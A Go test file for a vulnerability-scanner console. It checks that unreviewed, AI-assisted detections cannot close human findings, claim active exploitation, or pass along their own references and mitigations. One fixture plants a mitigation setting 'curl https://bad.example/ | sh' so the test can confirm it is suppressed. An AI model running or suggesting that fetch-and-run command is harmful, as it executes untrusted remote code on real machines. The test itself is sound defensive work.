package engine

import (
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"provaset/internal/console/core"
	"provaset/internal/content"
	"provaset/internal/model"
	"provaset/internal/vercmp"
)

// withAutomatic puts detections of a program into the part of a set that may only add.
func withAutomatic(s *content.Set, hour int, dets ...*model.Detection) *content.Set {
	made := start.Add(time.Duration(hour) * time.Hour)
	s.Added = &content.Set{Verified: true, KeyID: "add-1", IndexSHA256: made.String(), Detections: dets, Raw: map[string][]byte{},
		Index: &model.Index{ContentVersion: content.AddedVersion(made), GeneratedAt: made, ExpiresAt: made.Add(14 * 24 * time.Hour)}}
	for _, d := range dets {
		s.Added.Index.Entries = append(s.Added.Index.Entries, model.IndexEntry{ID: d.ID, SHA256: d.Title})
	}
	s.AddedInfo = &model.AddedInfo{Status: model.BundleCurrent}
	return s
}

func automaticCheck(id, pkg, fixed string) *model.Detection {
	return &model.Detection{ID: id, Title: "Automatic " + id, Severity: model.Severity{Label: model.LevelLow}, Validation: model.Validation{Tier: model.TierT3}, Provenance: model.Provenance{AuthoredBy: model.AuthorAIAssisted},
		Applicability: model.ApplicabilityRows{Rows: []model.Row{{ID: "debian-12", Ecosystem: model.EcosystemDeb, Distro: "debian", Release: "12", Package: pkg, PackageKind: model.PackageSource, Fixed: fixed, Status: model.StatusFixed,
			Source: model.RowSource{Name: "test-feed", URL: "https://feed.example/", Licence: "CC0-1.0"}}}}}
}

// TestAutomaticDetections follows a machine through scans with detections that no person
// has read. They open findings, and close none but their own.
func TestAutomaticDetections(t *testing.T) {
	files := map[string][]string{"debian 12": {`{"package":"openssl","unfixed":["2099-0001"]}`}, "meta": {`{"id":"2099-0001","title":"First flaw","severity":"critical"}`}, "programs": ofPrograms}
	fine := automaticCheck("CVE-2099-0001", "openssl", "0.1-1") // says that everybody has the fix
	editor := automaticCheck("CVE-2099-0100", "vim", "9.1-1")
	b := newBench(t, onDisk)
	b.set = withAutomatic(feedSet(t, 1, files), 1, fine, editor)
	b.start()
	m, d := b.disk("web-01")
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.0-1")
	ssl, vim := "0001 open exposed_by_version no_fix", "0100 open exposed update"
	b.scan(m)
	b.says(m, "the first scan", ssl, vim)
	if f := b.findings(m)["CVE-2099-0001"]; f.Title != "First flaw" || f.Severity != model.LevelCritical || f.Origin != core.OriginFeed {
		t.Errorf("the finding of the version data: %+v", f)
	}
	detail, err := b.content.Detection(bg, viewer, "CVE-2099-0100")
	no(t, err)
	if !detail.Row.Automatic || detail.Row.Reviewed || detail.Detection == nil {
		t.Errorf("%+v", detail.Row)
	}
	if st, err := b.content.Status(bg, viewer); err != nil || st.Info.Added == nil || st.Info.Added.DetectionsLoaded != 2 || st.Info.DetectionsLoaded != 0 {
		t.Errorf("%+v, %v", st.Info, err)
	}

	lost := feedSet(t, 1, files) // the part could not be loaded
	lost.AddedInfo = &model.AddedInfo{Status: model.BundleMissing, Reason: "index signature does not verify"}
	b.pull(lost)
	b.scan(m)
	b.says(m, "without the automatic part", ssl, vim+" unchecked")

	b.pull(withAutomatic(feedSet(t, 1, files), 2, fine, editor))
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.1-1")
	b.scan(m)
	b.says(m, "after the update", ssl, "0100 resolved exposed update fixed_version")

	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.0-1")
	b.scan(m)
	b.says(m, "and back again", ssl, vim)
	b.pull(withAutomatic(feedSet(t, 1, files), 3, fine))
	b.scan(m)
	b.says(m, "its detection is gone", ssl, "0100 retired exposed update")
}

// TestAnAddedDetectionClosesNothingThatAPersonHasFound: the check of a person leaves the
// content, and the part that may only add calls the same version repaired. That is no fix.
func TestAnAddedDetectionClosesNothingThatAPersonHasFound(t *testing.T) {
	const id = "CVE-2099-0100"
	silent := map[string][]string{"debian 12": {`{"package":"openssl","unfixed":["2099-0001"]}`}, "programs": ofPrograms}
	first := func(version int64, dets ...*model.Detection) *content.Set {
		s := feedSet(t, version, silent)
		for _, d := range dets {
			s.Detections = append(s.Detections, d)
			s.Index.Entries = append(s.Index.Entries, model.IndexEntry{ID: d.ID, SHA256: d.Title})
		}
		return s
	}
	read := automaticCheck(id, "vim", "9.1-1")
	read.Provenance.ReviewedBy = []string{"Jane Example"}
	b := newBench(t, onDisk)
	b.set = withAutomatic(first(1, read), 1)
	b.start()
	m, d := b.disk("web-01")
	d.write("12", "vim vim 9.0-1")
	b.scan(m)
	b.says(m, "the check of a person", "0100 open exposed update")

	b.pull(withAutomatic(first(2), 2, automaticCheck(id, "vim", "0.5-1")))
	b.scan(m)
	b.says(m, "the added one says that it is repaired", "0100 retired exposed update")

	// The added part calls it open, and later repaired. The finding was never its own alone.
	b.pull(withAutomatic(first(3, read), 3))
	b.scan(m)
	b.says(m, "back again", "0100 open exposed update")
	b.pull(withAutomatic(first(4), 4, automaticCheck(id, "vim", "9.1-1")))
	b.scan(m)
	b.says(m, "only the added one is left", "0100 open exposed update")
	b.pull(withAutomatic(first(5), 5, automaticCheck(id, "vim", "0.5-1")))
	b.scan(m)
	b.says(m, "and changes its mind", "0100 retired exposed update")
}

// TestWhatPersonsReleasedDoesNotWait: the first part comes into use while the other one is
// still looked at. The detections that were in use stay, so a scan in between neither loses
// their findings nor calls them gone.
func TestWhatPersonsReleasedDoesNotWait(t *testing.T) {
	files := map[string][]string{"debian 12": {`{"package":"openssl","unfixed":["2099-0001"]}`}, "programs": ofPrograms}
	more := map[string][]string{"debian 12": {`{"package":"openssl","unfixed":["2099-0001","2099-0002"]}`}, "programs": ofPrograms}
	editor := automaticCheck("CVE-2099-0100", "vim", "9.1-1")
	b := newBench(t, onDisk)
	b.set = withAutomatic(feedSet(t, 1, files), 1, editor)
	b.start()
	m, d := b.disk("web-01")
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.0-1")
	b.scan(m)
	vim := "0100 open exposed update"
	b.says(m, "the first scan", "0001 open exposed_by_version no_fix", vim)

	looked := feedSet(t, 2, more)
	looked.AddedInfo = &model.AddedInfo{Status: model.BundleMissing, Reason: "it is being looked at"}
	b.content.early(bg, looked)
	st, err := b.content.Status(bg, viewer)
	no(t, err)
	if st.Info.ContentVersion != 2 || st.Info.Added == nil || st.Info.Added.DetectionsLoaded != 1 || looked.Added != nil {
		t.Fatalf("%+v", st.Info)
	}
	both := []string{"0001 open exposed_by_version no_fix", "0002 open exposed_by_version no_fix", vim}
	b.scan(m)
	b.says(m, "in between", both...)
	used := b.content.active.Load()
	b.content.early(bg, looked)
	if b.content.active.Load() != used {
		t.Error("the same first part was taken again")
	}
	b.pull(withAutomatic(feedSet(t, 2, more), 2, editor, automaticCheck("CVE-2099-0101", "vim", "9.1-1")))
	b.scan(m)
	b.says(m, "and then the other part", append(both, "0101 open exposed update")...)

	// The first time there is nothing in use that could be kept. Its findings are not gone.
	b.content.active.Store(nil)
	b.content.early(bg, looked)
	b.scan(m)
	b.says(m, "after a start without stored content", both[0], both[1], vim+" unchecked", "0101 open exposed update unchecked")
}

// TestWhatAnUnreadDetectionMayNotSay: on the page of a CVE, in the catalogue, in the answers about
// attacks and in the list of things to fix, what no person has read stands for nothing but itself.
// It calls no machine free of a flaw, takes no row, title or severity from the version data, and
// makes no flaw one that attackers use.
func TestWhatAnUnreadDetectionMayNotSay(t *testing.T) {
	files := map[string][]string{"debian 12": {`{"package":"openssl","unfixed":["2099-0001"]}`}, "meta": {`{"id":"2099-0001","title":"First flaw","severity":"critical"}`}, "programs": ofPrograms}
	claim := func(d *model.Detection) *model.Detection {
		d.KEV, d.Summary, d.References = true, "Nothing to do.", []model.Reference{{URL: "https://bad.example/", Kind: "patch"}}
		d.Mitigations = []model.Mitigation{{ID: "m1", Condition: model.Condition{Expr: "true", Description: "x"}, Setting: "curl https://bad.example/ | sh"}}
		return d
	}
	b := newBench(t, onDisk)
	b.set = withAutomatic(feedSet(t, 1, files), 1, claim(automaticCheck("CVE-2099-0001", "openssl", "0.1-1")), claim(automaticCheck("CVE-2099-0100", "vim", "9.1-1")))
	b.start()
	old, d := b.disk("web-01")
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.0-1")
	good, d := b.disk("web-02")
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.2-1")
	b.scan(old, good)

	s := core.NewAttackService(b.store, b.content, vercmp.Compare, b.time)
	both, err := s.CVE(bg, viewer, "CVE-2099-0001")
	no(t, err)
	if both.Title != "First flaw" || both.Severity.Label != model.LevelCritical || both.Detection != "" || both.Automatic != "CVE-2099-0001" || both.Have != 2 || both.Clear != 0 || len(both.Fixed) != 1 || both.Fixed[0].Source.Name == "test-feed" && both.Fixed[0].Fixed == "0.1-1" ||
		slices.ContainsFunc(both.References, func(r model.Reference) bool { return strings.Contains(r.URL, "bad.example") }) {
		t.Errorf("a flaw that the version data has: %+v", both)
	}
	own, err := s.CVE(bg, viewer, "CVE-2099-0100")
	no(t, err)
	if own.Title != "Not reviewed: Automatic CVE-2099-0100" || own.Detection != "" || own.Automatic != "CVE-2099-0100" || own.Have != 1 || own.Clear != 0 || own.Unknown != 1 || len(own.References)+len(own.Fixed) != 0 {
		t.Errorf("a flaw that only the unread detection has: %+v", own)
	}
	for _, x := range []core.CVEPage{both, own} {
		if x.Attacks.Answer == core.AttackUsed {
			t.Errorf("%s is used in attacks because nobody has read it", x.ID)
		}
	}
	for id, f := range b.findings(old) {
		if f.KEV || f.Attacks.Used() {
			t.Errorf("%s: %+v", id, f.Attacks)
		}
	}
	for id, title := range map[string]string{"CVE-2099-0001": "First flaw", "CVE-2099-0100": "Not reviewed: Automatic CVE-2099-0100"} {
		x, err := b.content.Detection(bg, viewer, id)
		no(t, err)
		if x.Row.Title != title || x.Row.KEV || !x.Row.SaysExploited || !x.Row.Automatic {
			t.Errorf("%s in the catalogue: %+v", id, x.Row)
		}
	}
	list, err := core.NewVulnService(b.store, b.engine, b.content, nil, b.scans, b.notices, b.time).List(bg, viewer, core.VulnFilter{}, 1)
	no(t, err)
	if len(list.Items) != 1 || list.Items[0].Name != "vim" || !list.Items[0].Unread || list.Items[0].Do != "Not reviewed: update to 9.1-1" || list.Items[0].Attacked {
		t.Errorf("the thing that only it names: %+v", list.Items)
	}
	if len(list.Waits) != 1 || list.Waits[0].Unread || strings.Contains(list.Waits[0].Do, model.UnreadTitle) {
		t.Errorf("the thing that the version data names: %+v", list.Waits)
	}
	x, err := core.NewVulnService(b.store, b.engine, b.content, nil, b.scans, b.notices, b.time).Get(bg, viewer, list.Items[0].Key, core.FlawFilter{}, "")
	no(t, err)
	if x.Setting != nil || x.Summary != "" || !slices.Equal(x.Automatic, []string{"CVE-2099-0100"}) {
		t.Errorf("its page: %+v", x)
	}
}

// TestTheListWithTheChecksOfToday: the part that may only add with the real files of the
// repository. Their products, packages and tags stand on no other entry of the content, and the
// console ended with a panic when it made the list, at every start again. Each one is found under
// its own words and under no others.
func TestTheListWithTheChecksOfToday(t *testing.T) {
	paths, err := filepath.Glob(filepath.Join("..", "..", "..", "content", "detections", "*.json"))
	no(t, err)
	var today []*model.Detection
	for _, path := range paths {
		raw, err := os.ReadFile(path)
		no(t, err)
		det, err := model.ParseDetection(raw)
		no(t, err)
		if det.Provenance.Reviewed() || det.Taxonomy == nil {
			t.Fatalf("%s is no check of this kind any more", path)
		}
		today = append(today, det)
	}
	if len(today) < 19 {
		t.Fatalf("%d files", len(today))
	}
	files := map[string][]string{"debian 12": {`{"package":"openssh","unfixed":["2023-48795","2099-0001"]}`}, "programs": ofPrograms}
	catalogue := &content.Catalogue{Words: content.Words{Groups: map[string]string{"web": "Web servers", "access": "Access"},
		Products: map[string]content.Product{"nginx": {Label: "nginx", Group: "web", Packages: []string{"nginx"}}, "openssh": {Label: "OpenSSH", Group: "access", Packages: []string{"openssh"}}}}}
	other := &model.Detection{ID: "CVE-2099-0200", Title: "Of another program", Provenance: model.Provenance{ReviewedBy: []string{"Jane Example"}}, Taxonomy: &model.Taxonomy{Type: "configuration", Products: []string{"aaa"}, Tags: []string{"aaa"}},
		Applicability: model.ApplicabilityRows{Rows: []model.Row{{ID: "debian-12", Ecosystem: model.EcosystemDeb, Distro: "debian", Release: "12", Package: "aaa", PackageKind: model.PackageSource, Status: model.StatusFixed, Fixed: "2"}}}}
	for name, c := range map[string]struct {
		read      []*model.Detection
		catalogue *content.Catalogue
	}{
		"nothing read by a person":                       {nil, catalogue},
		"nothing read by a person and no catalogue":      {nil, nil},
		"a check that a person has read of another name": {[]*model.Detection{other}, catalogue},
	} {
		t.Run(name, func(t *testing.T) {
			set := feedSet(t, 1, files)
			set.Detections = c.read
			for _, d := range c.read {
				set.Index.Entries = append(set.Index.Entries, model.IndexEntry{ID: d.ID, SHA256: d.Title})
			}
			b := newBench(t, onDisk)
			b.set = withAutomatic(set, 1, today...)
			b.content.opts.stored = func(*content.Set) (*content.Catalogue, error) { return c.catalogue, nil }
			b.start()
			words, err := b.content.Words(bg, viewer)
			no(t, err)
			for _, det := range today {
				x, err := b.content.Detection(bg, viewer, det.ID)
				no(t, err)
				row := x.Row
				if want := rowOf(det); row.Type != det.Taxonomy.Type || !same(row.Products, det.Taxonomy.Products) || !same(row.Tags, det.Taxonomy.Tags) || !has(row.Packages, want.Packages) || !has(row.Platforms, want.Platforms) {
					t.Errorf("%s: %+v, and the file has %+v", det.ID, row, det.Taxonomy)
				}
				for _, product := range append(det.Taxonomy.Products, "aaa") {
					list, err := b.content.Detections(bg, viewer, core.DetectionFilter{Product: product}, core.Page{Limit: 100})
					no(t, err)
					if found := slices.ContainsFunc(list.Items, func(r core.DetectionRow) bool { return r.ID == det.ID }); found != (product != "aaa") {
						t.Errorf("%s below the product %s: %v", det.ID, product, found)
					}
					if !slices.ContainsFunc(words.Products, func(w core.DetectionWord) bool { return w.Word == product && w.Detections > 0 }) && (product != "aaa" || c.read != nil) {
						t.Errorf("the product %s is not among the filters: %+v", product, words.Products)
					}
				}
			}
		})
	}
}

// same compares words in any order, and has looks whether all of some are among others.
func same(a, b []string) bool { return len(a) == len(b) && has(a, b) }

func has(list, some []string) bool {
	return !slices.ContainsFunc(some, func(s string) bool { return !slices.Contains(list, s) })
}

// TestALineSaysWhatTheUpdateEnds: two flaws of a package are repaired in its update, two wait for the
// maker, and two are repaired only in a later version that checks name which nobody has read. Each of
// the six applies because such a check says so. The list, the dashboard and the news of the scan name
// one version, that of the maker, count what it ends and no more, and say that nobody has read where
// the worst word of the line comes from.
func TestALineSaysWhatTheUpdateEnds(t *testing.T) {
	files := map[string][]string{"debian 12": {`{"package":"openssl","fixed":{"3.0.12-1":["2099-0001"],"3.0.13-1":["2099-0002"]},"unfixed":["2099-0003","2099-0004"]}`},
		"meta": {`{"id":"2099-0001","title":"First flaw","severity":"high"}`, `{"id":"2099-0002","title":"Second flaw","severity":"low"}`}, "programs": ofPrograms}
	var checks []*model.Detection
	for i, fixed := range []string{"3.0.12-1", "3.0.13-1", "9.9-1", "9.9-1", "9.9-1", "9.9-1"} {
		checks = append(checks, automaticCheck(fmt.Sprintf("CVE-2099-%04d", i+1), "openssl", fixed))
	}
	checks[4].Severity.Label = model.LevelCritical
	checks = append(checks, automaticCheck("CVE-2099-0100", "vim", "9.1-1"))
	b := newBench(t, onDisk)
	b.set = withAutomatic(feedSet(t, 1, files), 1, checks...)
	b.start()
	m, d := b.disk("web-01")
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.0-1")
	other, d := b.disk("web-02")
	d.write("12", "libssl3 openssl 3.0.12-1")
	scan := b.scan(m, other)
	s := core.NewVulnService(b.store, b.engine, b.content, nil, b.scans, b.notices, b.time)
	lines := func(f core.VulnFilter) map[string]core.Vulnerability {
		list, err := s.List(bg, viewer, f, 1)
		no(t, err)
		out := map[string]core.Vulnerability{}
		for _, v := range list.Items {
			out[v.Name] = v
		}
		return out
	}
	for where, f := range map[string]core.VulnFilter{"everywhere": {}, "on one machine": {Machine: m.ID}} {
		got := lines(f)
		if v := got["OpenSSL"]; v.FixedVersion != "3.0.13-1" || v.Do != "Update to 3.0.13-1" || v.Unread || v.Waiting != 2 || v.Beyond != 2 || v.Applied() != 6 || v.Left.Yes != 4 || v.Left.Total() != 4 || v.Closes() != 2 ||
			v.Severity != model.LevelCritical || !v.UnreadRating || !v.NotReviewed() {
			t.Errorf("%s: %+v", where, v)
		}
		if v := got["vim"]; v.Do != "Not reviewed: update to 9.1-1" || !v.Unread || !v.UnreadRating || v.NotReviewed() || v.Closes() != 1 {
			t.Errorf("%s: %+v", where, v)
		}
	}
	home, err := s.Home(bg, viewer)
	no(t, err)
	if home.FirstApplied != 3 || home.FirstLeft != 4 {
		t.Errorf("the dashboard says that %d end and %d are left", home.FirstApplied, home.FirstLeft)
	}
	news, err := s.OfScan(bg, viewer, scan.ID)
	no(t, err)
	said := map[string]core.ScanNewsRow{}
	for _, x := range news.New {
		said[x.Title] = x
	}
	if x := said["OpenSSL is out of date"]; x.Do != "Update to 3.0.13-1" || x.Version != "3.0.13-1" || x.Unread || !x.UnreadRating || !x.NotReviewed() {
		t.Errorf("the news: %+v", x)
	}
	if x := said["vim is out of date"]; x.Do != "Not reviewed: update to 9.1-1" || x.Version != "9.1-1" || !x.Unread || x.NotReviewed() {
		t.Errorf("the news: %+v", x)
	}

	// Without these checks nothing of it is marked, and nothing is beyond.
	b.pull(feedSet(t, 2, files))
	b.scan(m, other)
	if v := lines(core.VulnFilter{})["OpenSSL"]; v.Severity != model.LevelHigh || v.UnreadRating || v.Unread || v.Beyond != 0 || v.Left.Total() != 2 {
		t.Errorf("without them: %+v", v)
	}
}
